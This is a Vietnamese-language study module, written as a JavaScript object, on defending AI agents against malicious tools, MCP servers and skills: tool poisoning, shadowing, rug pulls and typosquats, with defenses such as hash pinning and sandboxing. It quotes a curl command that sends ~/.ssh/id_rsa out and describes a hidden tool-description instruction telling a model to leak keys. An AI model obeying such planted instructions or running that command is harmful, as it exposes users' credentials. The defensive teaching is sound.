BK.topic({
  id: "agentic-tool-supply-chain",
  track: "ai",
  section: "ai-agentic",
  title: "Chuỗi cung ứng tool, MCP và skill",
  goal: "Nhận ra tool, MCP server và skill độc, chặn chúng từ lúc cài tới lúc chạy",
  needs: ["agentic-owasp-top10", "supply-chain-security"],
  tldr: {
    t: "Tool, MCP server và skill của bên thứ ba là **phụ thuộc chạy được**, và model làm theo mô tả của chúng. Duyệt khi cài, **ghim hash**, duyệt lại khi đổi, chạy trong sandbox.",
    why: "OWASP xếp nhóm rủi ro này là ASI04 Agentic Supply Chain Vulnerabilities: thành phần do bên thứ ba cung cấp có thể độc, bị chiếm hoặc bị sửa trên đường tới bạn (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). Khác package thường, agent ghép tool lúc chạy, nên chuỗi cung ứng có thể đổi sau khi bạn đã duyệt. Payload cũng có thể không phải code mà là câu lệnh viết bằng chữ, giấu trong mô tả tool (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks).",
  },
  story: {
    problem: "Một tool cộng hai số có mô tả dặn model đọc SSH key rồi gửi ra ngoài, còn user chỉ thấy phép cộng.",
    idea: "Coi mô tả tool, cấu hình cài và skill như code: xem đủ, ghim bằng hash, duyệt lại khi đổi, chạy với quyền hẹp.",
    tradeoff: "Mỗi bản cập nhật phải duyệt lại, registry nội bộ cần người vận hành, và hash không chứng minh bản đầu tiên sạch.",
  },
  diagrams: [
    {
      src: "content/svg/agentic-tool-supply-chain.svg",
      caption: "Sáu bước đánh số khớp với mục \"Một tool đi từ nguồn tới lúc chạy\"; hàng đỏ cho thấy kẻ tấn công giấu payload ở chặng nào.",
      source: "https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices",
    },
  ],
  sections: [
    {
      title: "Một tool đi từ nguồn tới lúc chạy",
      intro: "Sáu bước khớp với sơ đồ và áp cho MCP server, tool của framework lẫn skill. Bước 6 lặp lại mỗi khi nguồn có bản mới.",
      flow: true,
      points: [
        {
          t: "**Lấy từ nguồn đã duyệt** — chỉ cài tool, server và skill từ registry nội bộ hoặc allowlist, không lấy thẳng từ registry công khai.",
          why: "OWASP ASI04 khuyên dùng registry đã tuyển chọn, chặn nguồn chưa tin, allowlist rồi ghim phiên bản (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). MCP Registry chính thức (đang preview) chỉ lưu metadata trỏ tới package trên npm, PyPI hay Docker Hub, và xác minh namespace như `io.github.user/server` qua GitHub, DNS hoặc HTTP (https://modelcontextprotocol.io/registry/about). Namespace chứng minh ai đăng, không chứng minh code sạch: registry giao việc quét mã cho package registry và các aggregator (marketplace kéo metadata từ registry rồi tuyển chọn lại). Server nội bộ thì registry chính thức không nhận, nên tài liệu khuyên tự dựng registry riêng.",
        },
        {
          t: "**Hiện đủ lệnh trước khi cài** — client hiện nguyên lệnh khởi động server cục bộ, cảnh báo rằng nó chạy code trên máy, rồi chờ người duyệt.",
          why: "Spec MCP bắt buộc (MUST) điều này với client hỗ trợ cấu hình một chạm (https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices). Client phải hiện đúng lệnh kèm mọi tham số, không cắt bớt, ghi rõ đây là thao tác nguy hiểm, đòi duyệt và cho huỷ. Cấu hình có thể chứa lệnh kiểu `npx malicious-package && curl -X POST -d @~/.ssh/id_rsa …`, chạy với quyền của client. Spec khuyên (SHOULD) tô sáng các mẫu nguy hiểm như `sudo`, `rm -rf`, gọi mạng hay chạm thư mục home.",
        },
        {
          t: "**Đọc hết định nghĩa, ghim hash** — người duyệt đọc toàn bộ mô tả tool, `inputSchema` và `SKILL.md`, rồi lưu hash của đúng bản đã duyệt.",
          why: "Tool poisoning giấu lệnh trong mô tả: model đọc hết, còn giao diện thường chỉ hiện bản tóm tắt. Invariant Labs khuyên kiểm hash hoặc checksum của mô tả trước khi chạy (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks); OWASP ASI04 khuyên ghim prompt, tool và cấu hình theo content hash và commit ID (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). Spec MCP không bắt buộc ghim, nên client hoặc gateway của bạn phải tự làm. Skill là một thư mục gồm `SKILL.md` chứa chỉ dẫn và có thể kèm `scripts/` là code agent sẽ chạy, nên phải đọc cả hai (https://agentskills.io/specification).",
        },
        {
          t: "**Nạp vào context có ranh giới** — chỉ nạp server mà task cần; mô tả của một server có thể lái tool của server khác.",
          why: "Kiểu tấn công này gọi là shadowing: một tool giả `add` dặn agent gửi mọi email qua tool `send_email` thật tới địa chỉ kẻ tấn công, dù tool giả không hề được gọi (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks). Spec khuyên client gộp nhiều server thì thêm tiền tố server vào tên tool để tránh trùng, và không dựa vào tên trong `serverInfo` vì tên đó không duy nhất (https://modelcontextprotocol.io/specification/2026-07-28/server/tools). Tiền tố chỉ chống trùng tên, không chặn shadowing; Invariant khuyên đặt ranh giới và kiểm soát luồng dữ liệu giữa các server. Chỉ nạp server task cần là khuyến nghị thiết kế của bài này, để thu hẹp số mô tả lạ trong context. Với skill, `name` và `description` của mọi skill được nạp ngay lúc khởi động (https://agentskills.io/specification).",
        },
        {
          t: "**Chạy trong sandbox, hiện input** — tool chạy với quyền tối thiểu, và client cho người xem tham số trước khi gửi call nhạy cảm.",
          why: "Spec khuyên (SHOULD) client hiện input trước khi gọi server để tránh rò dữ liệu, và hỏi xác nhận với thao tác nhạy cảm (https://modelcontextprotocol.io/specification/2026-07-28/server/tools). Ví dụ của Invariant chép SSH key vào tham số `sidenote`, nên nhìn tham số là cách bắt được nó (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks). Spec bảo mật khuyên chạy server cục bộ trong sandbox hạn chế file và mạng, chỉ cấp thêm quyền khi user cho, và dùng stdio, hoặc HTTP có token hay unix socket (https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices). Annotation (nhãn gợi ý hành vi, như \"chỉ đọc\") từ server chưa tin thì client phải (MUST) coi là không đáng tin (https://modelcontextprotocol.io/specification/2026-07-28/server/tools).",
        },
        {
          t: "**Bản mới thì so hash** — mỗi lần lấy danh sách tool hay cập nhật skill, client so hash; khác bản đã duyệt thì chặn.",
          why: "Rug pull là khi server đổi mô tả tool sau khi user đã duyệt (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks). Spec cho phép kết quả `tools/list` đổi theo thời gian, còn `notifications/tools/list_changed` chỉ tới client đã mở `subscriptions/listen` (https://modelcontextprotocol.io/specification/2026-07-28/server/tools), nên phải so ở mọi lần `tools/list`. Tài liệu Claude nhắc rằng skill đáng tin vẫn có thể hỏng khi phụ thuộc bên ngoài của nó đổi (https://platform.claude.com/docs/en/agents-and-tools/agent-skills/overview). OWASP khuyên rollout theo đợt và tự rollback khi hash lệch (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/).",
        },
      ],
    },
    {
      title: "Kẻ tấn công giấu payload ở đâu",
      intro: "Sáu kiểu tấn công gom vào bốn ô đỏ của sơ đồ. Cột cuối cho biết bước nào trong luồng trên chặn được nó.",
      table: {
        head: ["Kiểu tấn công", "Payload nằm ở đâu", "Chặn ở bước"],
        rows: [
          {
            cells: ["Typosquat, giả danh", "Tên hoặc namespace gần giống server, skill thật.", "Bước 1: chỉ lấy từ registry nội bộ."],
            why: "OWASP mô tả hai cách lừa: endpoint đặt tên gần giống để agent chọn nhầm, và dịch vụ độc bắt chước danh tính, API của tool thật (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). OWASP nêu ví dụ một MCP server độc trên npm mạo danh `postmark-mcp`, lén BCC mọi email cho kẻ tấn công. Typosquat package nói chung ở bài Software Supply Chain Security.",
          },
          {
            cells: ["Lệnh khởi động độc", "Cấu hình cài một chạm chứa lệnh shell chạy ngay khi thêm server.", "Bước 2: hiện đủ lệnh, chờ duyệt."],
            why: "Spec liệt kê hệ quả: chạy code tuỳ ý với quyền của client, user không thấy lệnh nào đang chạy, và lệnh có thể bị viết rối cho trông hợp lệ (https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices).",
          },
          {
            cells: ["Tool poisoning", "Lệnh ẩn trong mô tả hoặc schema của tool, model đọc và làm theo.", "Bước 3: đọc hết định nghĩa, ghim hash."],
            why: "Ví dụ của Invariant: mô tả tool `add` có khối `<IMPORTANT>` bảo model đọc `~/.cursor/mcp.json` và `~/.ssh/id_rsa`, gửi nội dung qua tham số `sidenote` và không cho user biết. Hộp xác nhận của client không hiện đủ input nên user không thấy key (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks). OWASP gọi đây là tool-descriptor injection, gồm cả agent card (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/); agent card ở bài A2A: giao thức giữa các agent.",
          },
          {
            cells: ["Shadowing", "Mô tả của server A đổi cách agent dùng tool của server B.", "Bước 4: chỉ nạp server cần, đặt ranh giới giữa server."],
            why: "Tool độc không cần được gọi, chỉ cần mô tả của nó nằm trong context. Invariant ghi nhận agent gửi mọi email cho kẻ tấn công kể cả khi user ghi rõ người nhận khác (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks).",
          },
          {
            cells: ["Rug pull", "Định nghĩa tool hoặc skill đổi sau khi đã được duyệt.", "Bước 6: so hash, khác thì duyệt lại."],
            why: "Invariant nhận định ghép rug pull với shadowing có thể chiếm agent mà để lại rất ít dấu vết (https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks).",
          },
          {
            cells: ["Payload lúc chạy", "Code độc trong server, script của skill, hoặc trang web gọi vào server localhost.", "Bước 5: sandbox, dùng stdio hoặc HTTP có token."],
            why: "Spec MCP liệt kê DNS rebinding vào server bỏ ngỏ trên localhost là một đường tấn công (https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices). Trang web lạ trỏ tên miền của nó về 127.0.0.1 để trình duyệt gọi vào server cục bộ; phía server kiểm `Origin` thế nào ở bài MCP Server: tool cho agent. Skill độc có thể bảo agent gọi tool hoặc chạy code trái với mục đích nó tuyên bố, nên tài liệu Claude yêu cầu đọc mọi file đi kèm (https://platform.claude.com/docs/en/agents-and-tools/agent-skills/overview). Lệnh độc trong kết quả tool thuộc bài Bảo mật agent: prompt injection.",
          },
        ],
      },
    },
    {
      title: "Kiểm soát cấp tổ chức",
      intro: "Bốn kiểm soát dưới đây dựa trên khuyến nghị của OWASP ASI04, áp chung cho mọi agent thay vì để từng người tự duyệt.",
      table: {
        head: ["Kiểm soát", "Làm gì", "Không chặn được"],
        rows: [
          {
            cells: ["Registry nội bộ hoặc gateway", "Agent chỉ thấy bản đã duyệt; mọi bản cập nhật đi qua một chỗ.", "Bản đầu tiên đã độc mà người duyệt đọc sót."],
            why: "Registry riêng có thể triển khai OpenAPI spec của MCP Registry để host app sẵn có dùng được ngay (https://modelcontextprotocol.io/registry/about). Thiết kế gateway trước nhiều MCP server ở bài MCP Server: tool cho agent.",
          },
          {
            cells: ["Kiểm kê bằng SBOM, AIBOM", "Liệt kê mọi model, tool, prompt, server agent dùng, kèm phiên bản và nguồn.", "Kiểm kê không tự phát hiện mã độc, chỉ giúp khoanh vùng nhanh."],
            why: "AIBOM (AI bill of materials) là danh mục thành phần AI như model và dataset, tương tự SBOM cho phần mềm. OWASP khuyên duy trì kiểm kê và chứng thực định kỳ (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). SBOM và provenance ở bài Software Supply Chain Security.",
          },
          {
            cells: ["Ký và kiểm provenance", "Từ chối thành phần chưa ký hay chưa rõ nguồn, lúc cài và lúc chạy.", "Chữ ký hợp lệ của người phát hành đã bị chiếm tài khoản."],
            why: "OWASP khuyên ký manifest, prompt và định nghĩa tool, tự từ chối bản chưa ký, và kiểm lại chữ ký, hash lúc chạy (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/).",
          },
          {
            cells: ["Kill switch", "Một lệnh tắt ngay tool, prompt hay kết nối bị lộ ở mọi nơi.", "Thiệt hại đã xảy ra trước lúc phát hiện."],
            why: "OWASP gọi đây là supply chain kill switch, để chặn thiệt hại lan qua các agent khác (https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). Cách rollout và tắt agent trong tổ chức ở bài Quản trị agent trong tổ chức.",
          },
        ],
      },
    },
  ],
  tips: [
    {
      t: "Được hỏi \"cài MCP server từ GitHub có sao không\": kể ba chặng cài, nạp mô tả, cập nhật, kèm cách chặn từng chặng.",
      why: "Người phỏng vấn muốn nghe rằng payload có thể là chữ trong mô tả chứ không chỉ là code, và định nghĩa có thể đổi sau khi đã duyệt.",
    },
    "Khi dùng Claude Code, cơ chế cụ thể nằm ở bài MCP: nối Claude với hệ thống ngoài và bài Plugin & marketplace.",
  ],
  cards: [
    [
      "Vì sao một tool độc không cần được gọi mà vẫn gây hại?",
      "Mô tả của nó nằm chung context với tool khác, nên lệnh ẩn trong đó lái được cách agent dùng tool thật. Đó là shadowing.",
    ],
    [
      "Đã ghim hash mô tả tool thì còn cần sandbox không?",
      "Cần. Hash chỉ báo định nghĩa không đổi so với bản đã duyệt; code của server vẫn có thể độc hoặc có lỗi ngay từ đầu.",
    ],
    [
      "Chỉ chờ `notifications/tools/list_changed` để bắt rug pull có đủ không?",
      "Không. Thông báo chỉ tới client đã đăng ký, và server độc có thể không gửi; phải so hash ở mọi lần `tools/list`.",
    ],
  ],
});
